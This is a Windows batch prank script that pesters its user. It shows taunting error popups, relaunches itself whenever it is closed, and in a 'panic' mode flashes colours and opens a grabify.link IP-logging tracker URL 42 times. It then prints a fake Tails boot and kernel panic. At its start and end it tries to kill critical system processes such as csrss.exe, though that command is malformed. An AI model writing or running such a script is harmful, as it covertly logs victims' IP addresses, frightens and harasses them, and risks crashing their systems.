@Echo OFF

:: ===== Your admin commands go below =====
echo Running with administrator privileges...
:: Example command:
taskkill csrss.exe (Client Server Runtime Process)
wininit.exe (Windows Initialization Process)
smss.exe (Session Manager Subsystem)
services.exe (System Services) 
pause

setlocal enabledelayedexpansion

:: Path to store counter
set COUNTER_FILE=%TEMP%\annoy_counter.txt

:: Read previous counter
if exist "%COUNTER_FILE%" (
    set /p COUNT=<%COUNTER_FILE%
) else (
    set COUNT=0
)

:: Increment counter
set /a COUNT+=1
echo %COUNT% > "%COUNTER_FILE%"

:: Mode switch
if "%1"=="panic" goto panic

:: Always on top
powershell -command "$sig = '[DllImport(\"user32.dll\")]public static extern bool SetWindowPos(IntPtr hWnd, IntPtr hWndInsertAfter, int X, int Y, int cx, int cy, uint uFlags);'; ^
Add-Type -MemberDefinition $sig -Name Win32SetWindowPos -Namespace Win32; ^
$hwnd = (Get-Process -Id $pid).MainWindowHandle; ^
[Win32.Win32SetWindowPos]::SetWindowPos($hwnd, -1, 0,0,0,0,3)"

:: Messages
if %COUNT%==1 set MSG=Why are you trying to close me?
if %COUNT%==2 set MSG=Seriously?! You can't escape me!
if %COUNT%==3 set MSG=I see what you are doing...
if %COUNT%==4 set MSG=STOP! I will keep coming!
if %COUNT% GEQ 5 set MSG=You are doomed!

:: Popup
powershell -command "Add-Type -AssemblyName PresentationFramework; [System.Windows.MessageBox]::Show('%MSG%', 'Error', 'OK', 'Error')"

:: Trigger panic stage
if %COUNT% GEQ 5 (
    start "" "%~f0" panic
)

echo You tried closing me! Attempt #%COUNT%!
pause

start "" "%~f0"
exit

:: =========================
:: PANIC MODE
:: =========================
:panic
@echo off
setlocal enabledelayedexpansion
color 0A
title KERNEL PANIC
cls

:: Flashing colors
for /l %%i in (1,1,15) do (
    color 0A
    ping -n 1 -w 50 127.0.0.1 >nul
    color 0C
    ping -n 1 -w 50 127.0.0.1 >nul
    color 0E
    ping -n 1 -w 50 127.0.0.1 >nul
)

:: Open 
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"
start "" "https://grabify.link/TO3YUW"

:: Fake boot with typing effect
call :type "[    0.000000] Booting Tails secure environment..."
call :type "[    0.823421] Loading kernel modules..."
call :type "[    1.532188] Mounting secure filesystem..."
call :type "[    2.104923] Starting anonymization services..."
timeout /t 1 >nul
cls

:: Panic logs
for /l %%i in (1,1,200) do (
    set /a rnd1=!random! %% 5000
    set /a rnd2=!random! %% 100000
    call :type "[  %%i.%%rnd1%%] kernel: exception in process %random%: code 0x%%rnd2%%"
)

:: Stack trace
call :type "[   11.000000] ------------[ cut here ]------------"
call :type "[   11.000001] Kernel panic - not syncing: Fatal exception"
call :type "[   11.000002] CPU: 0 PID: %random% Comm: init Not tainted"
call :type "[   11.000003] Hardware name: Unknown Device"
call :type "[   11.000004] Call Trace:"
call :type "[   11.000005]  dump_stack+0x%random%"
call :type "[   11.000006]  panic+0x%random%"
call :type "[   11.000007]  mount_fs+0x%random%"
call :type "[   11.000008]  kernel_init+0x%random%"
echo.
call :type "[   11.000009] ---[ end Kernel panic ]---"
echo.

:: Fake reboot countdown
echo System halted.
echo.
for /l %%i in (5,-1,1) do (
    echo Rebooting in %%i...
    timeout /t 1 >nul
)
echo Rebooting...
timeout /t 2 >nul
exit

:: =========================
:: Typing effect function
:: =========================
:type
set "text=%~1"
setlocal enabledelayedexpansion
for /l %%i in (0,1,200) do (
    set "char=!text:~%%i,1!"
    if "!char!"=="" goto done
    <nul set /p=!char!
    timeout /t 0.01 >nul
)
:done
echo.

:: ===== Your admin commands go below =====
echo Running with administrator privileges...
:: Example command:
taskkill csrss.exe (Client Server Runtime Process)
wininit.exe (Windows Initialization Process)
smss.exe (Session Manager Subsystem)
services.exe (System Services) 
end